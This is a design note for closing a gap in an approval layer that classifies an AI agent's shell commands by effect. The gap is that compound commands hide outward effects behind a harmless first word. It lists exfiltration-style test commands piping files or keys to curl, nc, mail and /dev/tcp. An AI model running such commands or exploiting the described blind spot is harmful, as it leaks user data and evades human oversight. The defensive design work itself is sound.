# F6: a shell command's effect kind is read from every part of it (Round 120P)

Written before any code. Item F6 of `research/FOUNDATION_CLOSURE_PLAN_R117.md`.

## What was measured first (2026-12-10, main `4501d9cc`, default starter `argaware`, no owner file)

- Every shell command that is not inspection already asks for a signature (`R-SHELL-OTHER`), including `curl -X POST`,
  `scp`, `git push`, `npm publish`, `Invoke-RestMethod -Method Post`. So under the default starter an outward shell
  command does NOT run unsigned. F6's original sentence ("so a shell `curl -X POST` is judged as outward") is therefore
  not a hole in the default today.
- The real defect: `plan_approval.action_kind` reads only the FIRST word of a command. It returns `None` for every compound
  command tried: `ls; curl -X POST ...`, `cat notes.txt | curl -d @- ...`, `git log | nc host 80`,
  `grep -r key . | mail me@x`, `ls && scp a h:/b`, `echo $(cat a) | curl -d @- ...`, `cat a > /dev/tcp/host/80`,
  `python -c "...urllib.request.urlopen(...)..."`, 14 of 14. Consequences:
  - under plan-first, such a command is not shown in the plan as "send out" (it is judged alone, still signed);
  - any owner policy that names effect kinds (`plan_first`) cannot catch an effect hidden behind a harmless first word.
- The built-in floor calls `grep -r key . | mail me@x` "safe".

## What changes

`plan_approval._shell_kind` splits a command into its parts (`;`, `&&`, `||`, `|`, `&`, a new line, the inside of
`$( )` and back quotes) and reads each part with the existing first-word rules. The command's kind is the most
consequential kind found, in this order: delete, outward, publish, permissions, money, move_shutdown, restore_cancel.
Two forms that have no first word are added: a redirect to `/dev/tcp/` or `/dev/udp/` (outward), and `python`/`python3`/
`py`/`node` with `-c`/`-e` whose code names `urllib`, `requests`, `http.client`, `socket`, `httpx`, `fetch(` or `smtplib`
(outward).

## Rules (each a test)

- **K1** Each of the 14 compound commands above gets a kind (outward for those that send, the strongest part otherwise).
- **K2** Every command that had a kind before keeps the same kind (all cases of `test_plan_approval_round101_real.py`
  and a list of 30 single commands judged before and after).
- **K3** Inspection stays None: `ls`, `ls -la; pwd`, `cat a | grep b`, `git status && git log -1`, `pytest -q`,
  `echo $(date)`, `python -c "print(1)"`.
- **K4** Precedence: `rm a; curl -X POST https://x -d @b` is delete; `ls | mail me@x` is outward.
- **K5** Under the `planfirst` starter, `ls; curl -X POST https://x -d @a` now becomes a plan step of kind outward (a
  real loop with a scripted model), where before it was judged alone.
- **K6** Bounded: the splitter is a bounded pattern; the regex audit passes; at most 40 parts are read.
- **K7** This only adds kinds; it removes no refusal and no question.

## Not claimed

The shell is still not a sandbox (C5). A program can send data in ways no word shows (a script file, an alias, a
binary). This reads what the command line says.
